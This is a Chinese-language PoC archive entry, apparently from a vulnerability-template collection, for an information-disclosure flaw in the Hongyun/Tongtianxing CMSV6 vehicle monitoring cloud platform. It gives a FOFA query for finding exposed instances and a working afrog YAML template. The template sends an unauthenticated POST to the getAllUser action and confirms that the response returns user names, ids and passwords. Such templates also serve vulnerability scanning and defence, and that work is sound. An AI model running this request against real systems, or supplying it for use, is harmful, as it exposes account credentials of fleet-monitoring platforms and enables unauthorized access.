---
title: 'hongyun-tongtianxing-cms-v6-disclosure: 鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 鸿运(通天星CMSV6车载)
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-tongtianxing-cms-v6-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/KOsx_dsjCdIcxk8O2tU0rmpYZ85rnXm48NySwsjKpxd4uHCgS6ygKwaa_xx8ywHkcVxrnDqROKLY3jjKwF80yxchL86MKOxVkPc3d7D2doTZeqZzz7KboL2mduvIDv0cuhnuncN2nztEcgyB5o8daAcxc0k0Hw9dgPc7rt9A6Tex6zmyxiYsfyoGfvHe648UsPk
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/u010025272/article/details/136313798
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0xz_center%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://y4tacker.github.io/2024/05/18/year/2024/5/%E6%B5%85%E6%9E%90%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E5%AE%9A%E4%BD%8D%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_36334672/article/details/136450213
- https://cn-sec.com/archives/2608299.html
- https://cn-sec.com/archives/2528108.html
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0getAlser.acion%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2536289.html
- https://blog.csdn.net/qq_55213436/article/details/141201340
- https://github.com/myh0st/scripts/blob/master/hongyun-tongtianxing-cms-v6-fileread.py
- https://cn-sec.com/archives/2618775.html
---

# hongyun-tongtianxing-cms-v6-disclosure: 鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KOsx_dsjCdIcxk8O2tU0rmpYZ85rnXm48NySwsjKpxd4uHCgS6ygKwaa_xx8ywHkcVxrnDqROKLY3jjKwF80yxchL86MKOxVkPc3d7D2doTZeqZzz7KboL2mduvIDv0cuhnuncN2nztEcgyB5o8daAcxc0k0Hw9dgPc7rt9A6Tex6zmyxiYsfyoGfvHe648UsPk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：鸿运(通天星CMSV6车载)
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

鸿运主动安全监控云平台实现对计算资源、存储资源、网络资源、云应用服务进行7*24小时全时区、多地域、全方位、立体式、智能化的IT运维监控，保障IT系统安全、稳定、可靠运行。鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露漏洞。fofa: body="./open/webApi.html"||body="/808gps/"

## PoC

```yaml
id: hongyun-tongtianxing-cms-v6-disclosure

info:
  name: 鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    鸿运主动安全监控云平台实现对计算资源、存储资源、网络资源、云应用服务进行7*24小时全时区、多地域、全方位、立体式、智能化的IT运维监控，保障IT系统安全、稳定、可靠运行。鸿运(通天星CMSV6车载)主动安全监控云平台存在敏感信息泄露漏洞。
    fofa: body="./open/webApi.html"||body="/808gps/"
  reference:
    - https://mp.weixin.qq.com/s/6bCT1NqaeiyxzNyNrSEs7w
  tags: hongyun,tongtianxing,cms,disclosure
  created: 2024/02/28

rules:
  r0:
    request:
      method: POST
      path: /808gps/StandardLoginAction_getAllUser.action
      body: json=null
    expression: |
      response.status == 200 &&
      response.headers["content-type"].contains("application/json") &&
      response.body.bcontains(b'"password":') &&
      response.body.bcontains(b'"name":') &&
      response.body.bcontains(b'"id":') &&
      response.body.bcontains(b'"result":0')
expression: r0()
```

独立文件：[`pocs/2025/2025_hongyun-tongtianxing-cms-v6-disclosure-鸿运-通天星cmsv6车载-主动安全监控云平台存在敏感信息泄露.yaml`](../../pocs/2025/2025_hongyun-tongtianxing-cms-v6-disclosure-鸿运-通天星cmsv6车载-主动安全监控云平台存在敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-tongtianxing-cms-v6-disclosure.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/u010025272/article/details/136313798
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0xz_center%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://y4tacker.github.io/2024/05/18/year/2024/5/%E6%B5%85%E6%9E%90%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E5%AE%9A%E4%BD%8D%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_36334672/article/details/136450213
- https://cn-sec.com/archives/2608299.html
- https://cn-sec.com/archives/2528108.html
- https://github.com/DarkZ8854/ppp2/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%E5%B9%B3%E5%8F%B0getAlser.acion%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2536289.html
- https://blog.csdn.net/qq_55213436/article/details/141201340
- https://github.com/myh0st/scripts/blob/master/hongyun-tongtianxing-cms-v6-fileread.py
- https://cn-sec.com/archives/2618775.html
